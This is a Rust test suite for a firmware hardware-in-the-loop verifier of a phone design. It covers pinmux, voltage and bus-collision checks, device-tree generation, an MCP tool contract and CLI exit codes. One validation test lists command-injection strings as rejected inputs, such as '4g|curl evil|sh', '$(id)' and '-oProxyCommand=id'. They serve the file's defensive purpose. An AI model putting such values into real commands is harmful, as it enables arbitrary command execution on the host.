use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};

use fw_hil_mcp::{
    FwHilBundle, FwHilSession, FwHilSimResult, HilConfig, RESULT_BEGIN, RESULT_END,
    evaluate_fw_hil, fw_hil_tools, generate_dts, generate_ec_overlay, generate_hil_python_script,
    normalize_i2c_addr, parse_hil_result, validate_hil_config,
};
use phone_contract::intent::PinmuxAssignment;
use phone_contract::{
    ComponentTruth, ElectricalIntent, MAX_SCHEMA_TOKENS_PER_TOOL, handle_jsonrpc_value, sha256_hex,
    validate_tool_suite,
};
use serde_json::{Value, json};

fn examples_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
        .join("..")
        .join("examples")
}

fn load_baseline_bundle() -> FwHilBundle {
    let dir = examples_dir();
    let intent: ElectricalIntent = serde_json::from_str(
        &std::fs::read_to_string(dir.join("sample-electrical-intent.json")).expect("intent"),
    )
    .expect("parse intent");
    let truth: ComponentTruth = serde_json::from_str(
        &std::fs::read_to_string(dir.join("sample-component-truth.json")).expect("truth"),
    )
    .expect("parse truth");
    FwHilBundle {
        intent,
        truths: vec![truth],
        existing_dts: None,
        expected_dts_sha256: None,
        sim_results: None,
        hil: None,
    }
}

fn has_subcode(report: &phone_contract::VerifierReport, subcode: &str) -> bool {
    report
        .errors
        .iter()
        .any(|d| d.subcode.as_deref() == Some(subcode))
}

#[test]
fn positive_baseline_passes_clean_and_silent() {
    let bundle = load_baseline_bundle();
    let (report, proof, artifacts) = evaluate_fw_hil(&bundle, true);
    assert!(report.is_clean(), "expected clean report, got: {report:#?}");
    assert_eq!(proof.pad_conflicts, 0);
    assert_eq!(proof.voltage_conflicts, 0);
    assert_eq!(proof.bus_collisions, 0);
    assert!(proof.dts_in_sync);
    assert_eq!(proof.solver_backend, "analytic");
    assert_eq!(proof.generated_dts_sha256, artifacts.dts_sha256);

    let compact = report.to_compact_json();
    assert_eq!(compact["ok"], true);
    assert_eq!(compact["strict_failed"], false);
    assert!(compact.get("tool").is_none());
    assert!(compact.get("errors").is_none());
    assert!(compact.get("warnings").is_none());
    assert_eq!(
        compact["facts"]["generated_dts_sha256"],
        artifacts.dts_sha256
    );
    assert_eq!(compact["facts"]["solver_backend"], "analytic");
}

#[test]
fn codegen_is_deterministic_and_dts_well_formed() {
    let bundle = load_baseline_bundle();
    let dts1 = generate_dts(&bundle.intent);
    let dts2 = generate_dts(&bundle.intent);
    assert_eq!(dts1, dts2);
    assert_eq!(sha256_hex(dts1.as_bytes()), sha256_hex(dts2.as_bytes()));

    assert!(dts1.starts_with("/dts-v1/;\n"));
    assert!(dts1.contains("#address-cells = <1>;"));
    assert!(dts1.contains("#size-cells = <1>;"));
    assert!(dts1.contains("#size-cells = <0>;"));
    assert!(dts1.contains("openphone,board-id = \"openphone-v1-evt1-intent-fixture\";"));
    assert!(dts1.contains(&format!(
        "openphone,source-sha256 = \"{}\";",
        bundle.intent.source_sha256
    )));
    assert!(dts1.contains("reg = <0x25>;"));
    assert!(dts1.contains("@25 {"));
    assert!(dts1.contains("reg = <0x0>;"));
    assert!(dts1.contains("@0 {"));
    assert!(dts1.contains("rot-boot-chain {"));
    assert!(dts1.contains("kill-switches {"));

    let ov1 = generate_ec_overlay(&bundle.intent);
    let ov2 = generate_ec_overlay(&bundle.intent);
    assert_eq!(ov1, ov2);
    assert!(ov1.contains("openphone_ec_killswitches"));
    assert!(ov1.contains("openphone_ec_telemetry"));
}

#[test]
fn catches_pinmux_conflicts_and_truth_mux_mismatch() {
    // 1. Duplicate pad_id
    let mut b1 = load_baseline_bundle();
    b1.intent.pinmux_assignments.push(PinmuxAssignment {
        pad_id: String::from("PAD_SPI0_SCK"),
        peripheral: String::from("ec.ctrl.U3"),
        signal: String::from("EC_SPI_SCK"),
        bank_rail: String::from("1V8_AON"),
        peer_io_v: 1.8,
        mux_mode: String::from("ALT0_SPI0"),
        bus_id: Some(String::from("spi0")),
        i2c_addr_7bit: None,
    });
    assert!(has_subcode(
        &evaluate_fw_hil(&b1, true).0,
        "PINMUX_CONFLICT"
    ));

    // 2. ComponentTruth mux_functions mismatch
    let mut b2 = load_baseline_bundle();
    b2.truths[0]
        .pins
        .iter_mut()
        .find(|p| p.name == "SPI_DEV_SCK")
        .expect("SPI_DEV_SCK")
        .mux_functions = Some(vec![String::from("GPIO_A0")]);
    assert!(has_subcode(
        &evaluate_fw_hil(&b2, true).0,
        "PINMUX_CONFLICT"
    ));
}

#[test]
fn catches_io_bank_voltage_conflicts() {
    // 1. Missing rail
    let mut b1 = load_baseline_bundle();
    b1.intent.pinmux_assignments[0].bank_rail = String::from("MISSING_RAIL");
    assert!(has_subcode(
        &evaluate_fw_hil(&b1, true).0,
        "IO_BANK_VOLTAGE_CONFLICT"
    ));

    // 2. peer_io_v mismatch
    let mut b2 = load_baseline_bundle();
    b2.intent.pinmux_assignments[0].peer_io_v = 3.3;
    assert!(has_subcode(
        &evaluate_fw_hil(&b2, true).0,
        "IO_BANK_VOLTAGE_CONFLICT"
    ));

    // 3. Exceeds ComponentTruth abs_max_v
    let mut b3 = load_baseline_bundle();
    b3.truths[0]
        .pins
        .iter_mut()
        .find(|p| p.name == "SPI_DEV_SCK")
        .expect("SPI_DEV_SCK")
        .abs_max_v = 1.75;
    assert!(has_subcode(
        &evaluate_fw_hil(&b3, true).0,
        "IO_BANK_VOLTAGE_CONFLICT"
    ));
}

#[test]
fn catches_bus_addr_and_spi_cs_collisions_but_allows_same_peripheral_i2c() {
    assert_eq!(
        normalize_i2c_addr("0x25"),
        Some((0x25, String::from("0x25")))
    );
    assert_eq!(
        normalize_i2c_addr("0X25"),
        Some((0x25, String::from("0x25")))
    );
    assert_eq!(normalize_i2c_addr("37"), Some((37, String::from("0x25"))));

    // Baseline shares 0x25 between SCL and SDA of power.pmic.U5 -> valid
    assert!(evaluate_fw_hil(&load_baseline_bundle(), true).0.is_clean());

    // Distinct peripheral on i2c1 with decimal "37" (== 0x25) -> collision
    let mut b1 = load_baseline_bundle();
    b1.intent.pinmux_assignments.push(PinmuxAssignment {
        pad_id: String::from("PAD_I2C1_ALT"),
        peripheral: String::from("ec.ctrl.U3"),
        signal: String::from("EC_I2C_SDA"),
        bank_rail: String::from("1V8_AON"),
        peer_io_v: 1.8,
        mux_mode: String::from("ALT1_I2C1"),
        bus_id: Some(String::from("i2c1")),
        i2c_addr_7bit: Some(String::from("37")),
    });
    assert!(has_subcode(
        &evaluate_fw_hil(&b1, true).0,
        "BUS_ADDR_COLLISION"
    ));

    // Distinct peripherals sharing SPI CS line on spi0 -> collision
    let mut b2 = load_baseline_bundle();
    b2.intent.pinmux_assignments.push(PinmuxAssignment {
        pad_id: String::from("PAD_SPI0_CS_A"),
        peripheral: String::from("security.rot.U2"),
        signal: String::from("SPI0_NSS"),
        bank_rail: String::from("1V8_AON"),
        peer_io_v: 1.8,
        mux_mode: String::from("ALT0_SPI0"),
        bus_id: Some(String::from("spi0")),
        i2c_addr_7bit: None,
    });
    b2.intent.pinmux_assignments.push(PinmuxAssignment {
        pad_id: String::from("PAD_SPI0_CS_B"),
        peripheral: String::from("ec.ctrl.U3"),
        signal: String::from("spi0_nss"),
        bank_rail: String::from("1V8_AON"),
        peer_io_v: 1.8,
        mux_mode: String::from("ALT0_SPI0"),
        bus_id: Some(String::from("spi0")),
        i2c_addr_7bit: None,
    });
    assert!(has_subcode(
        &evaluate_fw_hil(&b2, true).0,
        "BUS_ADDR_COLLISION"
    ));
}

#[test]
fn catches_dts_drift_and_pre_silicon_boot_failures() {
    let mut b1 = load_baseline_bundle();
    let fresh_dts = generate_dts(&b1.intent);
    b1.existing_dts = Some(fresh_dts.clone());
    b1.expected_dts_sha256 = Some(sha256_hex(fresh_dts.as_bytes()));
    assert!(evaluate_fw_hil(&b1, true).0.is_clean());

    b1.existing_dts = Some(String::from("/dts-v1/; / { model = \"stale\"; };\n"));
    b1.expected_dts_sha256 = Some("0".repeat(64));
    let (r1, p1, _) = evaluate_fw_hil(&b1, true);
    assert!(!p1.dts_in_sync);
    assert!(has_subcode(&r1, "DTS_NETLIST_DRIFT"));
    assert_eq!(r1.errors.len(), 2);

    let mut b2 = load_baseline_bundle();
    b2.sim_results = Some(FwHilSimResult {
        solver: String::from("dtc+qemu+renode"),
        host: Some(String::from("solver-host")),
        image: Some(String::from("cellphone-solvers:v0.1.0")),
        dtc_ok: true,
        dtc_roundtrip_sha_ok: true,
        qemu_boot_ok: true,
        renode_ok: true,
        elapsed_ms: Some(2500),
        dtc_stderr: None,
        qemu_output: Some(String::from(
            "OPENPHONE_BOOT_OK DTB_MAGIC=OK ROT_ATTEST=PASS\n",
        )),
        renode_output: Some(String::from("RENODE_EC_PLATFORM_OK\n")),
    });
    let (r_ok, p_ok, _) = evaluate_fw_hil(&b2, true);
    assert!(r_ok.is_clean());
    assert_eq!(p_ok.solver_backend, "dtc+qemu+renode");
    assert_eq!(r_ok.facts["solver_backend"], "dtc+qemu+renode");

    b2.sim_results.as_mut().expect("sim").qemu_boot_ok = false;
    let (r_bad, _, _) = evaluate_fw_hil(&b2, true);
    assert!(has_subcode(&r_bad, "PRE_SILICON_BOOT_FAIL"));
}

#[test]
fn hil_config_validation_script_and_sentinel_parsing() {
    let valid_cfg = HilConfig {
        host: String::from("solver-host"),
        ..HilConfig::default()
    };
    assert!(validate_hil_config(&valid_cfg).is_ok());

    let empty_host_err = validate_hil_config(&HilConfig {
        host: String::new(),
        ..valid_cfg.clone()
    })
    .expect_err("should reject empty host");
    assert!(
        empty_host_err.contains("host must be non-empty (set CG_SOLVER_HOST or pass --host)"),
        "unexpected error message: {empty_host_err}"
    );

    for bad_host in [
        "solver-host;id",
        "solver-host|sh",
        "solver-host$(id)",
        "solver-host`id`",
        "solver-host bad",
        "solver-host\nfoo",
        "",
        "-oProxyCommand=id",
    ] {
        let cfg = HilConfig {
            host: String::from(bad_host),
            ..valid_cfg.clone()
        };
        assert!(
            validate_hil_config(&cfg).is_err(),
            "should reject host `{bad_host}`"
        );
    }
    for bad_img in [
        "",
        "--privileged",
        "img:v1 evil",
        "img\t1",
        "img;id",
        "img|sh",
        "img$(id)",
        "img`id`",
    ] {
        let cfg = HilConfig {
            image: String::from(bad_img),
            ..valid_cfg.clone()
        };
        assert!(
            validate_hil_config(&cfg).is_err(),
            "should reject image `{bad_img}`"
        );
    }
    for bad_mem in [
        "",
        "-m",
        "4g foo",
        "4g\r",
        "4g|curl evil|sh",
        "4g$(id)",
        "4g;id",
        "4g`id`",
    ] {
        let cfg = HilConfig {
            memory: String::from(bad_mem),
            ..valid_cfg.clone()
        };
        assert!(
            validate_hil_config(&cfg).is_err(),
            "should reject memory `{bad_mem}`"
        );
    }
    let zero_cpu = HilConfig {
        cpus: 0,
        ..valid_cfg.clone()
    };
    assert!(validate_hil_config(&zero_cpu).is_err());

    let bundle = load_baseline_bundle();
    let dts = generate_dts(&bundle.intent);
    let script = generate_hil_python_script(&dts, &bundle.intent.source_sha256, &valid_cfg);
    assert!(script.contains("dtc"));
    assert!(script.contains("dtc_warn_text"));
    assert!(script.contains("not dtc_warn_text"));
    assert!(script.contains("qemu-system-aarch64"));
    assert!(script.contains("0x44000000"));
    assert!(script.contains("0x40200000"));
    assert!(script.contains("-nic"));
    assert!(script.contains("renode"));
    assert!(script.contains("stm32f4.repl"));
    assert!(script.contains("TemporaryDirectory"));
    assert!(script.contains(RESULT_BEGIN));
    assert!(script.contains(RESULT_END));

    let sample = format!(
        "noise before\n{RESULT_BEGIN}\n{}\n{RESULT_END}\nnoise after\n",
        json!({
            "solver": "dtc+qemu+renode",
            "host": "solver-host",
            "image": "cellphone-solvers:v0.1.0",
            "dtc_ok": true,
            "dtc_roundtrip_sha_ok": true,
            "qemu_boot_ok": true,
            "renode_ok": true,
            "elapsed_ms": 1400
        })
    );
    let parsed = parse_hil_result(&sample).expect("parse sentinel JSON");
    assert_eq!(parsed.solver, "dtc+qemu+renode");
    assert!(parsed.dtc_ok && parsed.qemu_boot_ok && parsed.renode_ok);
    assert!(parse_hil_result("no markers here").is_err());
}

#[test]
fn mcp_four_verb_contract_budget_strict_rollback_and_export() {
    let tools = fw_hil_tools();
    let est =
        validate_tool_suite(&tools, MAX_SCHEMA_TOKENS_PER_TOOL).expect("tool suite under budget");
    assert!(est <= MAX_SCHEMA_TOKENS_PER_TOOL, "tokens={est}");

    let mut session = FwHilSession::new();
    let init = handle_jsonrpc_value(
        &mut session,
        json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize" }),
    )
    .expect("initialize resp");
    assert_eq!(init["result"]["serverInfo"]["name"], "fw-hil-mcp");

    let valid_json = serde_json::to_string(&load_baseline_bundle()).expect("serialize");
    let eval_ok = handle_jsonrpc_value(
        &mut session,
        json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": { "name": "eval", "arguments": { "code": valid_json, "strict": true } }
        }),
    )
    .expect("eval ok resp");
    assert_eq!(eval_ok["result"]["isError"], false);

    let cp = handle_jsonrpc_value(
        &mut session,
        json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": { "name": "tx", "arguments": { "action": "checkpoint", "tag": "clean" } }
        }),
    )
    .expect("tx resp");
    assert_eq!(cp["result"]["isError"], false);

    let mut bad = load_baseline_bundle();
    bad.intent.pinmux_assignments[0].peer_io_v = 3.3;
    let bad_json = serde_json::to_string(&bad).expect("serialize bad");
    let eval_fail = handle_jsonrpc_value(
        &mut session,
        json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": { "name": "eval", "arguments": { "code": bad_json, "strict": true } }
        }),
    )
    .expect("eval fail resp");
    assert_eq!(eval_fail["result"]["isError"], true);
    assert_eq!(
        session
            .state()
            .last_proof
            .as_ref()
            .expect("proof")
            .voltage_conflicts,
        0
    );

    let topic = handle_jsonrpc_value(
        &mut session,
        json!({
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": { "name": "inspect", "arguments": { "topic": "codegen" } }
        }),
    )
    .expect("topic resp");
    assert!(
        topic["result"]["content"][0]["text"]
            .as_str()
            .expect("text")
            .contains("ec-zephyr.overlay")
    );

    let tmp = std::env::temp_dir().join(format!("fw_hil_export_test_{}", std::process::id()));
    let out_json = tmp.join("report.json");
    let exp = handle_jsonrpc_value(
        &mut session,
        json!({
            "jsonrpc": "2.0",
            "id": 6,
            "method": "tools/call",
            "params": { "name": "export", "arguments": { "path": out_json.to_str().expect("path"), "emit_meta": true } }
        }),
    )
    .expect("export resp");
    assert_eq!(exp["result"]["isError"], false);
    assert!(tmp.join("report.json").is_file());
    assert!(tmp.join("report.dts").is_file());
    assert!(tmp.join("ec-zephyr.overlay").is_file());
    let sidecar_path = tmp.join("report.json.sculta-meta.json");
    assert!(sidecar_path.is_file());
    let meta: Value = serde_json::from_str(&std::fs::read_to_string(&sidecar_path).expect("meta"))
        .expect("parse meta");
    assert_eq!(meta["schema_version"], "1.0");
    let _ = std::fs::remove_dir_all(&tmp);
}

#[test]
fn cli_exit_codes_0_1_2_3() {
    let bin = env!("CARGO_BIN_EXE_fw-hil-mcp");
    let dir = examples_dir();

    // Exit 0 on baseline
    let ok = Command::new(bin)
        .args([
            "eval",
            dir.join("sample-electrical-intent.json")
                .to_str()
                .expect("path"),
            "--truth",
            dir.join("sample-component-truth.json")
                .to_str()
                .expect("path"),
        ])
        .output()
        .expect("run ok");
    assert_eq!(
        ok.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&ok.stderr)
    );
    let ok_val: Value = serde_json::from_slice(&ok.stdout).expect("valid json");
    assert_eq!(ok_val["ok"], true);

    // Exit 1 on invalid JSON via stdin
    let mut bad_json_cmd = Command::new(bin)
        .args(["eval", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn bad json");
    bad_json_cmd
        .stdin
        .as_mut()
        .expect("stdin")
        .write_all(b"{not valid json")
        .expect("write");
    let bad_json_out = bad_json_cmd.wait_with_output().expect("wait");
    assert_eq!(bad_json_out.status.code(), Some(1));

    // Exit 2 on missing file
    let missing = Command::new(bin)
        .args(["eval", "/nonexistent/does-not-exist.json"])
        .output()
        .expect("run missing");
    assert_eq!(missing.status.code(), Some(2));

    // Exit 3 on strict L1 violation
    let mut bad = load_baseline_bundle();
    bad.intent.pinmux_assignments[0].peer_io_v = 3.3;
    let payload = serde_json::to_vec(&bad).expect("vec");
    let mut fail_cmd = Command::new(bin)
        .args(["eval", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn fail");
    fail_cmd
        .stdin
        .as_mut()
        .expect("stdin")
        .write_all(&payload)
        .expect("write");
    let fail_out = fail_cmd.wait_with_output().expect("wait");
    assert_eq!(fail_out.status.code(), Some(3));
    let fail_val: Value = serde_json::from_slice(&fail_out.stdout).expect("valid report json");
    assert_eq!(fail_val["ok"], false);
    assert_eq!(fail_val["strict_failed"], true);
}

#[test]
fn revb_bus_compatibles_and_ec_overlay_ina232_hold_time() {
    let mut bundle = load_baseline_bundle();
    bundle.intent.pinmux_assignments.extend([
        PinmuxAssignment {
            pad_id: String::from("AP_M42_I2S0_SCLK_TX"),
            peripheral: String::from("audio.codec.U8"),
            signal: String::from("SCLK"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2S0"),
            bus_id: Some(String::from("ap_i2s0")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AH39_UART2_TX_M0"),
            peripheral: String::from("ap.core.U1"),
            signal: String::from("UART2_TX_M0"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("UART2_M0"),
            bus_id: Some(String::from("ap_uart2_m0")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AR1_SDMMC_CLK"),
            peripheral: String::from("radio.wifi_bt.U25"),
            signal: String::from("SDIO_CLK"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("SDMMC"),
            bus_id: Some(String::from("ap_sdmmc")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AR38_FSPI_D0_M2"),
            peripheral: String::from("memory.boot_nor.U24"),
            signal: String::from("DI_IO0"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("FSPI_M2"),
            bus_id: Some(String::from("ap_fspi_m2")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AY11_USB20_OTG_DP"),
            peripheral: String::from("usb.conn.J1"),
            signal: String::from("OTG0_DP"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("USB2_OTG0"),
            bus_id: Some(String::from("ap_usb2_otg0")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("INA_U30_I2C1_SCL"),
            peripheral: String::from("telemetry.ina_cpu.U30"),
            signal: String::from("SCL"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C_SLAVE"),
            bus_id: Some(String::from("ec_i2c1")),
            i2c_addr_7bit: Some(String::from("0x4A")),
        },
        PinmuxAssignment {
            pad_id: String::from("EC_PB13_I2C2_SCL"),
            peripheral: String::from("ec.ctrl.U3"),
            signal: String::from("PB13"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("AF4_I2C2"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: Some(String::from("0x38")),
        },
        PinmuxAssignment {
            pad_id: String::from("EC_PA15_SPI3_NSS"),
            peripheral: String::from("security.nor_mux.U43"),
            signal: String::from("S1A_CS_N"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("AF6_SPI3"),
            bus_id: Some(String::from("ec_spi3")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("EC_PC5_BB_RI_WAKE"),
            peripheral: String::from("security.bb_ri_gate.U46"),
            signal: String::from("Y"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("WKUP5"),
            bus_id: None,
            i2c_addr_7bit: None,
        },
    ]);

    let (report, _, _) = evaluate_fw_hil(&bundle, true);
    assert!(report.is_clean(), "expected clean report, got: {report:#?}");

    let dts = generate_dts(&bundle.intent);
    for compat in [
        "openphone,i2s-bus",
        "openphone,uart-bus",
        "openphone,sdmmc-bus",
        "openphone,fspi-bus",
        "openphone,usb-bus",
        "openphone,i2c-bus",
        "openphone,spi-bus",
    ] {
        assert!(dts.contains(compat), "missing `{compat}` in DTS:\n{dts}");
    }

    let ov = generate_ec_overlay(&bundle.intent);
    assert!(ov.contains("openphone_ec_buses"), "overlay:\n{ov}");
    assert!(ov.contains("openphone_ec_gpios"), "overlay:\n{ov}");
    assert!(
        ov.contains("openphone,min-sda-hold-ns = <100>;"),
        "expected INA232 hold time in overlay:\n{ov}"
    );
    assert!(ov.contains("openphone,bus-id = \"ec_i2c1\";"));
    assert!(ov.contains("openphone,bus-id = \"ap_ec_i2c\";"));
    assert!(ov.contains("openphone,bus-id = \"ec_spi3\";"));
    assert!(ov.contains("EC_PC5_BB_RI_WAKE"));
}

#[test]
fn revb_collisions_uart2_i2c_0x38_0x4a_and_3v3_on_1v8_aon() {
    // 1. UART2_M0 (AH39) pad collision
    let mut b_uart = load_baseline_bundle();
    b_uart.intent.pinmux_assignments.extend([
        PinmuxAssignment {
            pad_id: String::from("AP_AH39_UART2_TX_M0"),
            peripheral: String::from("ap.core.U1"),
            signal: String::from("UART2_TX_M0"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("UART2_M0"),
            bus_id: Some(String::from("ap_uart2_m0")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AH39_UART2_TX_M0"),
            peripheral: String::from("camera.csi_iso.U40"),
            signal: String::from("CAM_I2C_SCL"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C1_M0"),
            bus_id: Some(String::from("ap_i2c1_m0")),
            i2c_addr_7bit: None,
        },
    ]);
    assert!(has_subcode(
        &evaluate_fw_hil(&b_uart, true).0,
        "PINMUX_CONFLICT"
    ));

    // 2. Duplicate 0x38 on ap_ec_i2c
    let mut b_38 = load_baseline_bundle();
    b_38.intent.pinmux_assignments.extend([
        PinmuxAssignment {
            pad_id: String::from("EC_PB13_I2C2_SCL"),
            peripheral: String::from("ec.ctrl.U3"),
            signal: String::from("PB13"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("AF4_I2C2"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: Some(String::from("0x38")),
        },
        PinmuxAssignment {
            pad_id: String::from("AP_OTHER_0X38"),
            peripheral: String::from("sensors.aux.U99"),
            signal: String::from("SCL"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C2_M0"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: Some(String::from("0x38")),
        },
    ]);
    assert!(has_subcode(
        &evaluate_fw_hil(&b_38, true).0,
        "BUS_ADDR_COLLISION"
    ));

    // 3. Duplicate 0x4a on ec_i2c1 (case-insensitive)
    let mut b_4a = load_baseline_bundle();
    b_4a.intent.pinmux_assignments.extend([
        PinmuxAssignment {
            pad_id: String::from("INA_U30_I2C1_SCL"),
            peripheral: String::from("telemetry.ina_cpu.U30"),
            signal: String::from("SCL"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C_SLAVE"),
            bus_id: Some(String::from("ec_i2c1")),
            i2c_addr_7bit: Some(String::from("0x4a")),
        },
        PinmuxAssignment {
            pad_id: String::from("INA_DUP_I2C1_SCL"),
            peripheral: String::from("telemetry.ina_dup.U98"),
            signal: String::from("SCL"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C_SLAVE"),
            bus_id: Some(String::from("ec_i2c1")),
            i2c_addr_7bit: Some(String::from("0x4A")),
        },
    ]);
    assert!(has_subcode(
        &evaluate_fw_hil(&b_4a, true).0,
        "BUS_ADDR_COLLISION"
    ));

    // 4. 3.3 V peer_io_v on 1V8_AON
    let mut b_v = load_baseline_bundle();
    b_v.intent.pinmux_assignments.push(PinmuxAssignment {
        pad_id: String::from("EC_PB5_PCM_MUX_SEL"),
        peripheral: String::from("audio.pcm_mux.U45"),
        signal: String::from("SEL"),
        bank_rail: String::from("1V8_AON"),
        peer_io_v: 3.3,
        mux_mode: String::from("GPIO_PP"),
        bus_id: None,
        i2c_addr_7bit: None,
    });
    assert!(has_subcode(
        &evaluate_fw_hil(&b_v, true).0,
        "IO_BANK_VOLTAGE_CONFLICT"
    ));
}

#[test]
fn ec_overlay_uses_canonical_sw1_to_sw5_sense_index_order() {
    let bundle = load_baseline_bundle();
    let ov = generate_ec_overlay(&bundle.intent);

    let expected = [
        ("kill_sw_cell", "cellular", 0usize),
        ("kill_sw_wifi", "wifi_bt", 1usize),
        ("kill_sw_mic", "microphone", 2usize),
        ("kill_sw_cam", "camera", 3usize),
        ("kill_sw_gnss", "gnss", 4usize),
    ];
    for (node, domain, idx) in expected {
        let needle = format!(
            "\t\t{node} {{\n\t\t\tlabel = \"{node}\";\n\t\t\topenphone,domain = \"{domain}\";\n\t\t\topenphone,sense-index = <{idx}>;"
        );
        assert!(
            ov.contains(&needle),
            "expected canonical sense-index {idx} for {node} ({domain}) in overlay:\n{ov}"
        );
    }
}

#[test]
fn i2c_bus_emits_controller_props_without_synthetic_reg_zero() {
    let mut bundle = load_baseline_bundle();
    bundle.intent.pinmux_assignments.extend([
        PinmuxAssignment {
            pad_id: String::from("AP_AK39_I2C2_SCL_M0"),
            peripheral: String::from("ap.core.U1"),
            signal: String::from("I2C2_SCL_M0"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C2_M0"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("AP_AM40_I2C2_SDA_M0"),
            peripheral: String::from("ap.core.U1"),
            signal: String::from("I2C2_SDA_M0"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("I2C2_M0"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: None,
        },
        PinmuxAssignment {
            pad_id: String::from("EC_PB13_I2C2_SCL"),
            peripheral: String::from("ec.ctrl.U3"),
            signal: String::from("PB13"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("AF4_I2C2"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: Some(String::from("0x38")),
        },
        PinmuxAssignment {
            pad_id: String::from("EC_PB14_I2C2_SDA"),
            peripheral: String::from("ec.ctrl.U3"),
            signal: String::from("PB14"),
            bank_rail: String::from("1V8_AON"),
            peer_io_v: 1.8,
            mux_mode: String::from("AF4_I2C2"),
            bus_id: Some(String::from("ap_ec_i2c")),
            i2c_addr_7bit: Some(String::from("0x38")),
        },
    ]);

    for (label, text) in [
        ("dts", generate_dts(&bundle.intent)),
        ("overlay", generate_ec_overlay(&bundle.intent)),
    ] {
        let bus_start = text
            .find("ap_ec_i2c {")
            .unwrap_or_else(|| panic!("missing ap_ec_i2c in {label}:\n{text}"));
        let bus_slice = &text[bus_start..];
        let bus_end = bus_slice
            .find("\n\t};")
            .or_else(|| bus_slice.find("\n\t\t};"))
            .unwrap_or(bus_slice.len());
        let block = &bus_slice[..bus_end];

        assert!(
            !block.contains("ap-core-u1@0"),
            "synthetic controller child node leaked into {label} ap_ec_i2c:\n{block}"
        );
        assert!(
            !block.contains("reg = <0x0>;"),
            "synthetic reg = <0x0> leaked into {label} ap_ec_i2c:\n{block}"
        );
        assert!(
            block.contains("openphone,controller-peripheral = \"ap.core.U1\";"),
            "missing controller-peripheral in {label}:\n{block}"
        );
        assert!(
            block.contains("openphone,controller-signals = \"I2C2_SCL_M0\", \"I2C2_SDA_M0\";"),
            "missing controller-signals in {label}:\n{block}"
        );
        assert!(
            block.contains("openphone,controller-mux-modes = \"I2C2_M0\";"),
            "missing controller-mux-modes in {label}:\n{block}"
        );
        assert!(
            block.contains("openphone,controller-bank-rails = \"1V8_AON\";"),
            "missing controller-bank-rails in {label}:\n{block}"
        );
        assert!(
            block.contains("ec-ctrl-u3@38 {"),
            "missing real target ec-ctrl-u3@38 in {label}:\n{block}"
        );
        assert!(
            block.contains("reg = <0x38>;"),
            "missing real target reg = <0x38> in {label}:\n{block}"
        );
    }
}
